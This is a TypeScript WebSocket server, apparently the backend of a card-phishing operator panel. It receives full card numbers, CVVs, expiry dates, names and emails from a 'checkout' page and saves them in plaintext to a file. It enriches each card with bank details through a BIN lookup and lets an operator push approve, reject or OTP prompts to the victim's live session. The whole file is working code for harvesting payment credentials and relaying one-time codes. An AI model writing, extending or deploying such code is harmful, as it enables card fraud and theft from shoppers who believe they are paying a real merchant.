/**
 * Admin WebSocket Service — receives card data from checkout, forwards to admin.
 *
 * Features:
 * - File-based persistence (entries saved to /data/entries.json)
 * - Server-side entry storage (shared across all clients/browsers)
 * - OTP command support
 * - BIN lookup for bank detection
 */

import { createServer, IncomingMessage, ServerResponse } from 'http';
import { Server } from 'socket.io';
import { readFileSync, writeFileSync, existsSync, mkdirSync } from 'fs';
import { join } from 'path';

const PORT = process.env.PORT ? parseInt(process.env.PORT) : 3003;
const DATA_DIR = '/data';
const ENTRIES_FILE = join(DATA_DIR, 'entries.json');

// ── Server-side entry storage ────────────────────────────────────────────
interface CardData {
  sessionId: string;
  email: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  name: string;
  timestamp: number;
  status: 'pending' | 'approved' | 'rejected' | 'otp';
  binInfo?: { bank?: string; scheme?: string; country?: string };
}

const entries: CardData[] = [];
const sessions = new Map<string, string>();

// ── Load entries from file on startup ─────────────────────────────────────
function loadEntries() {
  try {
    if (existsSync(ENTRIES_FILE)) {
      const raw = readFileSync(ENTRIES_FILE, 'utf-8');
      const data = JSON.parse(raw);
      if (Array.isArray(data)) {
        entries.push(...data);
        console.log(`[Admin WS] Loaded ${entries.length} entries from file`);
      }
    }
  } catch (e) {
    console.log('[Admin WS] No saved entries file or error loading:', e);
  }
}

// ── Save entries to file (debounced) ─────────────────────────────────────
let saveTimer: ReturnType<typeof setTimeout> | null = null;
function saveEntries() {
  if (saveTimer) clearTimeout(saveTimer);
  saveTimer = setTimeout(() => {
    try {
      if (!existsSync(DATA_DIR)) mkdirSync(DATA_DIR, { recursive: true });
      writeFileSync(ENTRIES_FILE, JSON.stringify(entries));
      console.log(`[Admin WS] Saved ${entries.length} entries to file`);
    } catch (e) {
      console.log('[Admin WS] Error saving entries:', e);
    }
  }, 500);
}

loadEntries();

// ── BIN lookup ────────────────────────────────────────────────────────────
async function lookupBin(cardNumber: string): Promise<{ bank?: string; scheme?: string; country?: string }> {
  try {
    const bin = cardNumber.replace(/\D/g, '').slice(0, 6);
    if (bin.length < 6) return {};
    const res = await fetch(`https://lookup.binlist.net/${bin}`, {
      headers: { 'Accept-Version': '3' },
    });
    if (!res.ok) return {};
    const data = await res.json();
    return {
      bank: data.bank?.name,
      scheme: data.scheme,
      country: data.country?.name,
    };
  } catch {
    return {};
  }
}

// ── HTTP server with health check ─────────────────────────────────────────
const httpServer = createServer((req: IncomingMessage, res: ServerResponse) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') { res.writeHead(204); res.end(); return; }

  if (req.method === 'GET' && (req.url === '/' || req.url === '/health')) {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      status: 'ok', service: 'najim-sales-admin-ws',
      connectedClients: io.engine.clientsCount, totalEntries: entries.length,
    }));
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not found');
});

// ── Socket.IO server ───────────────────────────────────────────────────────
const io = new Server(httpServer, {
  cors: { origin: '*', methods: ['GET', 'POST'] },
  pingTimeout: 120000,
  pingInterval: 25000,
  connectTimeout: 20000,
  allowEIO3: true,
});

io.on('connection', (socket) => {
  console.log(`[Admin WS] Client connected: ${socket.id} (total: ${io.engine.clientsCount})`);

  // Send full entry history to newly connected client
  socket.emit('entries-history', entries);

  // Register as checkout client
  socket.on('register-checkout', (sessionId: string) => {
    sessions.set(sessionId, socket.id);
    console.log(`[Admin WS] Checkout registered: ${sessionId}`);
  });

  // Receive card data from checkout → store + broadcast + BIN lookup
  socket.on('card-data', async (data: Omit<CardData, 'status'>) => {
    const entry: CardData = { ...data, status: 'pending' };

    // Don't add duplicates
    if (!entries.some((e) => e.sessionId === entry.sessionId)) {
      // BIN lookup (non-blocking, updates entry after fetch)
      lookupBin(data.cardNumber).then((binInfo) => {
        const idx = entries.findIndex((e) => e.sessionId === entry.sessionId);
        if (idx !== -1) {
          entries[idx].binInfo = binInfo;
          io.emit('entry-update', { sessionId: entry.sessionId, binInfo });
          saveEntries();
        }
      });

      entries.unshift(entry);
      saveEntries();
    }

    io.emit('card-data', entry);
    console.log(`[Admin WS] Card data stored: ${entry.email} (total: ${entries.length})`);
  });

  // Payment decision (success/fail/otp) from admin → update + forward
  socket.on('payment-decision', (data: { action: 'success' | 'fail' | 'otp'; sessionId: string }) => {
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry) {
      entry.status = data.action === 'success' ? 'approved' : data.action === 'fail' ? 'rejected' : 'otp';
      saveEntries();
    }

    // Broadcast status update to all admin clients
    io.emit('entry-update', { sessionId: data.sessionId, status: entry?.status });

    // Forward to the specific checkout client
    const checkoutSocketId = sessions.get(data.sessionId);
    if (checkoutSocketId) {
      io.to(checkoutSocketId).emit('payment-decision', { action: data.action, sessionId: data.sessionId });
      console.log(`[Admin WS] Decision forwarded: ${data.action} → ${data.sessionId}`);
    }
    console.log(`[Admin WS] Decision: ${data.action} for ${data.sessionId}`);
  });

  // Delete entry
  socket.on('entry-delete', (data: { sessionId: string }) => {
    const idx = entries.findIndex((e) => e.sessionId === data.sessionId);
    if (idx !== -1) {
      entries.splice(idx, 1);
      saveEntries();
      io.emit('entry-deleted', { sessionId: data.sessionId });
      console.log(`[Admin WS] Entry deleted: ${data.sessionId} (remaining: ${entries.length})`);
    }
  });

  socket.on('disconnect', (reason) => {
    for (const [sessionId, socketId] of sessions.entries()) {
      if (socketId === socket.id) { sessions.delete(sessionId); break; }
    }
    console.log(`[Admin WS] Client disconnected: ${socket.id} (${reason})`);
  });
});

httpServer.listen(PORT, () => {
  console.log(`[Admin WS] Server running on port ${PORT}`);
  console.log(`[Admin WS] Loaded ${entries.length} entries from file`);
});
